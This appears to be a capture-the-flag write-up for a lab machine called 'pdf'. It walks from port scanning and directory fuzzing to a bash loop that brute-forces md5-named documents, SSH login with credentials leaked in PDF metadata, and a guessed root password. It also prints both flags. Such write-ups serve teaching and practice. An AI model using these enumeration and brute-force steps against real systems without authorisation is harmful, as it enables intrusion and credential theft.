# PDF — CTF Writeup

**Target:** `172.20.10.2` (hostname: `pdf`)
**Difficulty:** Easy
**Flags:**
- User: `flag{user-8d8b7d129eff7655df8d68bc7c23bfde}`
- Root: `flag{root-21d72a06840925613b0ea50e84587620}`

---

## 1. Reconnaissance

Started with a full TCP port scan using `nmap`:

```bash
nmap -sV -sC -p- -T4 --min-rate 5000 172.20.10.2
```

Results:

| Port | Service | Version |
|------|---------|---------|
| 22   | ssh     | OpenSSH 8.4p1 Debian 5+deb11u3 |
| 80   | http    | Apache httpd 2.4.62 (Debian) — "The Evolution of PDF Format" |
| 8080 | http    | Golang net/http server — "File Management System" |


The web server on port 80 hosts a static informational page about the history of the PDF format.

![alt text](image.png)

---

## 2. Enumeration

### 2.1 Viewing page source

Checking the page source of the port 80 site revealed a comment in the footer:

```html
<!-- Footer -->
<!-- hint: .txt -->
```

![alt text](image-1.png)

### 2.2 Directory/file fuzzing

Armed with the `.txt` extension hint, fuzzed the web root with `ffuf`:

```bash
ffuf -u http://172.20.10.2/FUZZ -e .txt -w '/home/shalopai/Desktop/directory-list-lowercase-2.3-medium.txt'
```

Interesting hits:

```
server-status   [Status: 403]
hint.txt        [Status: 200, Size: 44]
```

### 2.3 Reading the hint

```
http://172.20.10.2/hint.txt
```

Content:

```
What's the ultimate answer to the universe?
```

![alt text](image-2.png)

A classic reference to *The Hitchhiker's Guide to the Galaxy* — the answer is **42**.

---

## 3. Gaining Access to the File Management System (port 8080)

Port 8080 presented a **File Management System** that requires an access token before anything else can be used.

![alt text](image-3.png)

Submitting `42` (the hint answer) as the token granted access to the file viewer:

> "on port 8080 access granted after entering 42"

![alt text](image-4.png)

The UI shows a filename field with the placeholder example:

```
c4ca4238a0b923820dcc509a6f75849b.pdf
```

Which is `md5("1")`. This hints that **document filenames are MD5 hashes of sequential integers**, and the app fetches them via:

```
http://172.20.10.2:8080/view/?filename=<md5_hash>.pdf
```

with a session cookie (`session_token=42`) required for authorization.

---

## 4. Brute-forcing Document Names

Since filenames are `md5(n).pdf` for some range of integers, wrote a small script to generate and download documents `1`–`100`:

```bash
#!/bin/bash

for i in $(seq 1 100); do
    hash=$(echo -n "$i" | md5sum | awk '{print $1}')
    wget "http://172.20.10.2:8080/view/?filename=${hash}.pdf" \
         --header="Cookie: session_token=42" \
         -O "${hash}.pdf"
done
```

Almost all requests returned small boilerplate PDFs (~1191–1194 bytes), except one outlier:

```
72b32a1f754ba1c09b3695e0cb6cde7f.pdf   -> 1219 bytes
```

This corresponds to `md5(57)`, confirming the hunch that **document #57** was different from the rest.

![alt text](image-5.png)

---

## 5. Extracting Credentials from PDF Metadata

Inspecting the raw contents of `72b32a1f754ba1c09b3695e0cb6cde7f.pdf`:

```bash
cat 72b32a1f754ba1c09b3695e0cb6cde7f.pdf
```

The PDF metadata object contained:

```
/Producer (  FPDF 1.7)
/Title (Document 57)
/Subject (File Management System Document)
/Author (welcome:lamar57)
```

The `/Author` field leaks a `username:password` pair:

```
welcome : lamar57
```

---

## 6. Initial Access via SSH

Used the leaked credentials to log in over SSH:

```bash
ssh welcome@172.20.10.2
# password: lamar57
```

Successfully authenticated, then grabbed the user flag:

```bash
welcome@pdf:~$ cat user.txt
flag{user-8d8b7d129eff7655df8d68bc7c23bfde}
```

---

## 7. Privilege Escalation

Given the pattern established earlier (document/answer **57**), tried `57` as the `root` password with `su`:

```bash
welcome@pdf:~$ su root
Password: 57
```

Escalation succeeded, and the root flag was retrieved:

```bash
root@pdf:/home/welcome# cat /root/root.txt
flag{root-21d72a06840925613b0ea50e84587620}
```

---

## 8. Summary / Attack Chain

1. **Recon** — `nmap` revealed ports 22 (SSH), 80 (static site), 8080 (file management app).
2. **Source code review** on port 80 → HTML comment hints at a `.txt` file.
3. **Fuzzing** with `ffuf` → discovers `hint.txt`.
4. **Hint** → "ultimate answer to the universe" → `42`.
5. **Token bypass** on port 8080 using `42` → access to file viewer.
6. **Logic flaw**: documents are named `md5(n).pdf` for sequential integers → brute-forced 1–100.
7. **Anomaly detection**: document `57` differs in size from all others.
8. **Metadata leak**: PDF `/Author` field embeds SSH credentials (`welcome:lamar57`).
9. **SSH login** as `welcome` → user flag.
10. **Privilege escalation**: reused the number `57` as the `root` password → root flag.

### Key Takeaways
- Never expose sequential/predictable identifiers (MD5 of small integers is trivially brute-forceable).
- Don't embed credentials in document metadata (Author, Producer, etc.) — always strip metadata before publishing files.
- Avoid reusing "theme" numbers (like a puzzle answer) as actual passwords across the system.
- Hardcoded tokens (`42`) for "authorization" provide no real security.